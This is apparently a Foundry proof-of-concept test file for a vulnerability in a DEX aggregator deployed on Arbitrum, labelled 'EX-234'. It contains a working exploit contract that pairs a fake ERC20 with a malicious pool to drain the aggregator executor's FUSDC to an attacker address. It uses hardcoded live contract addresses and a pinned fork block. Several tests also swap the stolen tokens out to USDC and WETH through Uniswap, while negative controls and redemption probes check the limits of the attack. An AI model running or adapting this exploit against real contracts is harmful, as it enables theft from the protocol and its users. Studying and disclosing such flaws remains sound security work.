// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IERC20L {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function deposit() external payable;
}

interface IFluidToken {
    function erc20Out(uint256 amount) external returns (uint256);
    function underlyingToken() external view returns (address);
    function underlyingLp() external view returns (address);
}

interface ISlingshotNew {
    struct TradeFormat { address moduleAddress; bytes encodedCalldata; }
    function executeTrades(
        address fromToken, address toToken, uint256 fromAmount, TradeFormat[] calldata trades,
        uint256 finalAmountMin, address recipient, bool feeInInput, uint256 feeAmount
    ) external payable;
    function executioner() external view returns (address);
    function approvalHandler() external view returns (address);
    function moduleRegistry() external view returns (address);
    function nativeToken() external view returns (address);
    function wrappedNativeToken() external view returns (address);
}

interface IUniV3Factory {
    function getPool(address, address, uint24) external view returns (address);
}

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// @dev Combined minimal ERC20 (fromToken) + malicious Curve pool, identical to the dossier PoC.
contract Exploit {
    address constant CORE = 0xAA135b6EB5943B6EB9a6C0d2b4d9184454159670;
    address constant MOD = 0x8571eb9b18201dFA3e48fFc5c37B61b52f63A975;
    address constant HANDLER = 0x846f737CC05f2fB104c03DcA71E1228351001c42;
    address constant FUSDC = 0x4CFA50B7Ce747e2D61724fcAc57f24B748FF2b2A;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public beneficiary;
    constructor(address b) {
        beneficiary = b;
        balanceOf[address(this)] = 1;
        allowance[address(this)][HANDLER] = 1;
    }
    function approve(address s, uint256 v) external returns (bool) { allowance[msg.sender][s] = v; return true; }
    function transfer(address t, uint256 v) external returns (bool) {
        require(balanceOf[msg.sender] >= v, "bal"); balanceOf[msg.sender] -= v; balanceOf[t] += v; return true;
    }
    function transferFrom(address f, address t, uint256 v) external returns (bool) {
        uint256 a = allowance[f][msg.sender]; require(a >= v, "allow");
        allowance[f][msg.sender] = a - v; require(balanceOf[f] >= v, "bal");
        balanceOf[f] -= v; balanceOf[t] += v; return true;
    }
    function exchange(int128, int128, uint256 dx, uint256) external {
        require(IERC20L(FUSDC).transferFrom(msg.sender, beneficiary, dx), "f");
        require(IERC20L(WETH).transfer(msg.sender, 1), "w");
    }
    function attack() external payable {
        require(msg.value == 1, "v");
        IERC20L(WETH).deposit{value: 1}();
        ISlingshotNew.TradeFormat[] memory tr = new ISlingshotNew.TradeFormat[](1);
        tr[0] = ISlingshotNew.TradeFormat(MOD, abi.encodeWithSignature(
            "swap(address,address,address,int128,int128,uint256,bool,bool)",
            address(this), FUSDC, FUSDC, int128(0), int128(1), uint256(0), true, false
        ));
        ISlingshotNew(CORE).executeTrades(address(this), WETH, 1, tr, 1, beneficiary, false, 0);
    }
}

/// @title EX-234 fresh-pin Arbitrum fork proof + exit + negative control
/// Run: RPC_URL=<arb rpc> forge test --fork-url $RPC_URL --fork-block-number 537905263 -vv
contract EX234LiveStateTest is Test {
    address constant NEW_CORE = 0xAA135b6EB5943B6EB9a6C0d2b4d9184454159670;
    address constant NEW_EXEC = 0x3C6A4e49Ef7584033A0956eac0e5DE3feEDf69E0;
    address constant NEW_REGISTRY = 0x493248DBe86CF948EE3842E976e53Ca89caAb158;
    address constant NEW_HANDLER = 0x846f737CC05f2fB104c03DcA71E1228351001c42;
    address constant NEW_MODULE = 0x8571eb9b18201dFA3e48fFc5c37B61b52f63A975;
    address constant OLD_CORE = 0x5543550d65813c1Fa76242227CbBA0A28a297771;
    address constant OLD_EXEC = 0x63850f9dCcfc839534d5Dc69333403c90C10c6FD;
    address constant FUSDC = 0x4CFA50B7Ce747e2D61724fcAc57f24B748FF2b2A;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant DAI = 0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1;
    address constant USDC_E = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant SWAP_ROUTER02 = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    address constant UNI_V3_FACTORY = 0x1F98431c8aD98523631AE4a59f267346ea31F984;
    address constant ATTACKER = address(0xBEEF);

    function test_live_state_at_pin() public {
        assertEq(block.chainid, 42161, "chain");
        assertEq(block.number, 26739772, "L1 block at L2 pin");
        assertEq(ISlingshotNew(NEW_CORE).executioner(), NEW_EXEC, "exec");
        assertEq(ISlingshotNew(NEW_CORE).approvalHandler(), NEW_HANDLER, "handler");
        assertEq(ISlingshotNew(NEW_CORE).moduleRegistry(), NEW_REGISTRY, "registry");
        assertEq(ISlingshotNew(NEW_CORE).wrappedNativeToken(), WETH, "weth");
        (bool ok, bytes memory ret) = NEW_REGISTRY.staticcall(abi.encodeWithSignature("isModule(address)", NEW_MODULE));
        assertTrue(ok && abi.decode(ret, (bool)), "module not registered");
        assertEq(IERC20L(FUSDC).balanceOf(NEW_EXEC), 91328, "exec FUSDC");
        assertEq(IERC20L(FUSDC).balanceOf(OLD_EXEC), 851, "old exec FUSDC dust");
        assertEq(IERC20L(USDC_E).balanceOf(OLD_EXEC), 1555, "old exec USDC.e dust");
        assertEq(IERC20L(DAI).balanceOf(OLD_CORE), 13e18, "old core DAI");
        assertEq(OLD_CORE.balance, 28100000000000000, "old core ETH");
        assertEq(NEW_EXEC.balance, 0, "exec native");
        assertEq(IERC20L(WETH).balanceOf(NEW_EXEC), 0, "exec WETH");
        assertEq(IERC20L(USDC).balanceOf(NEW_EXEC), 0, "exec USDC");
        address pool = IUniV3Factory(UNI_V3_FACTORY).getPool(WETH, USDC, 500);
        assertTrue(pool.code.length > 0, "no WETH/USDC 500 pool");
    }

    function _runExploit() internal returns (uint256 deployGas, uint256 attackGas, uint256 fbal) {
        uint256 beforeF = IERC20L(FUSDC).balanceOf(NEW_EXEC);
        uint256 oldCoreEth = OLD_CORE.balance;
        uint256 oldCoreDai = IERC20L(DAI).balanceOf(OLD_CORE);
        uint256 g = gasleft();
        Exploit e = new Exploit(ATTACKER);
        deployGas = g - gasleft();
        vm.deal(ATTACKER, 1 ether);
        g = gasleft();
        vm.prank(ATTACKER);
        e.attack{value: 1}();
        attackGas = g - gasleft();
        fbal = IERC20L(FUSDC).balanceOf(ATTACKER);
        emit log_named_uint("exec FUSDC before", beforeF);
        emit log_named_uint("exec FUSDC after", IERC20L(FUSDC).balanceOf(NEW_EXEC));
        emit log_named_uint("attacker FUSDC", fbal);
        emit log_named_uint("deploy gas", deployGas);
        emit log_named_uint("attack gas", attackGas);
        require(IERC20L(FUSDC).balanceOf(NEW_EXEC) == 0, "exec not drained");
        require(fbal == beforeF && beforeF > 0, "attacker gain mismatch");
        require(OLD_CORE.balance == oldCoreEth, "old core eth changed");
        require(IERC20L(DAI).balanceOf(OLD_CORE) == oldCoreDai, "old core dai changed");
    }

    function _swapFusdcToUsdc(uint24 fee) internal returns (uint256 out, uint256 gasUsed) {
        (, , uint256 fbal) = _runExploit();
        vm.startPrank(ATTACKER);
        IERC20L(FUSDC).approve(SWAP_ROUTER02, fbal);
        uint256 g = gasleft();
        out = ISwapRouter02(SWAP_ROUTER02).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: FUSDC, tokenOut: USDC, fee: fee, recipient: ATTACKER,
                amountIn: fbal, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        gasUsed = g - gasleft();
        vm.stopPrank();
        emit log_named_uint("swap fee", fee);
        emit log_named_uint("fusdc in", fbal);
        emit log_named_uint("usdc out", out);
        emit log_named_uint("swap gas", gasUsed);
        require(IERC20L(USDC).balanceOf(ATTACKER) >= out && out > 0, "no usdc out");
    }

    function test_exploit_exit_uniswap_fee100() public {
        (uint256 out,) = _swapFusdcToUsdc(100);
        assertGt(out, 0, "fee100 no exit");
    }

    function test_exploit_exit_uniswap_fee3000() public {
        (uint256 out,) = _swapFusdcToUsdc(3000);
        assertGt(out, 0, "fee3000 no exit");
    }

    function test_negative_fluid_erc20Out_reverts() public {
        (, , uint256 fbal) = _runExploit();
        vm.prank(ATTACKER);
        (bool ok,) = FUSDC.call(abi.encodeWithSignature("erc20Out(uint256)", fbal));
        assertFalse(ok, "Fluid erc20Out unexpectedly succeeded");
        emit log_named_uint("fluid erc20Out reverted, fUSDC", fbal);
    }

    function test_exit_swap_USDC_to_WETH() public {
        (uint256 usdcBal,) = _swapFusdcToUsdc(500);
        vm.startPrank(ATTACKER);
        IERC20L(USDC).approve(SWAP_ROUTER02, usdcBal);
        uint256 g = gasleft();
        uint256 out = ISwapRouter02(SWAP_ROUTER02).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: USDC, tokenOut: WETH, fee: 500, recipient: ATTACKER,
                amountIn: usdcBal, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        uint256 swapGas = g - gasleft();
        vm.stopPrank();
        emit log_named_uint("usdc in", usdcBal);
        emit log_named_uint("weth out", out);
        emit log_named_uint("swap gas", swapGas);
        require(IERC20L(WETH).balanceOf(ATTACKER) >= out, "weth not received");
        assertGt(out, 0, "no weth out");
    }

    function test_negative_control_unregistered_module_reverts() public {
        Exploit e = new Exploit(ATTACKER);
        ISlingshotNew.TradeFormat[] memory tr = new ISlingshotNew.TradeFormat[](1);
        tr[0] = ISlingshotNew.TradeFormat(address(0xdead), abi.encodeWithSignature(
            "swap(address,address,address,int128,int128,uint256,bool,bool)",
            address(e), FUSDC, FUSDC, int128(0), int128(1), uint256(0), true, false
        ));
        vm.deal(ATTACKER, 1 ether);
        vm.prank(ATTACKER);
        (bool ok,) = NEW_CORE.call(abi.encodeWithSignature(
            "executeTrades(address,address,uint256,(address,bytes)[],uint256,address,bool,uint256)",
            address(e), WETH, 1, tr, 1, ATTACKER, false, 0
        ));
        assertFalse(ok, "unregistered module accepted");
        assertEq(IERC20L(FUSDC).balanceOf(NEW_EXEC), 91328, "exec changed");
    }

    function test_exploit_exit_uniswap_fee500() public {
        (uint256 out,) = _swapFusdcToUsdc(500);
        emit log_named_uint("fee500 usdc out", out);
        require(out > 0, "no out");
    }

    function test_probe_fluid_partial_redeem() public {
        _runExploit();
        uint256[5] memory amts = [uint256(10000), 30000, 32500, 32700, 32734];
        for (uint256 i; i < amts.length; i++) {
            uint256 snap = vm.snapshot();
            vm.prank(ATTACKER);
            (bool ok, bytes memory ret) = FUSDC.call(abi.encodeWithSignature("erc20Out(uint256)", amts[i]));
            emit log_named_uint("probe amount", amts[i]);
            emit log_named_uint("probe ok", ok ? 1 : 0);
            if (ok && ret.length >= 32) emit log_named_uint("probe ret", abi.decode(ret, (uint256)));
            vm.revertTo(snap);
        }
    }
}
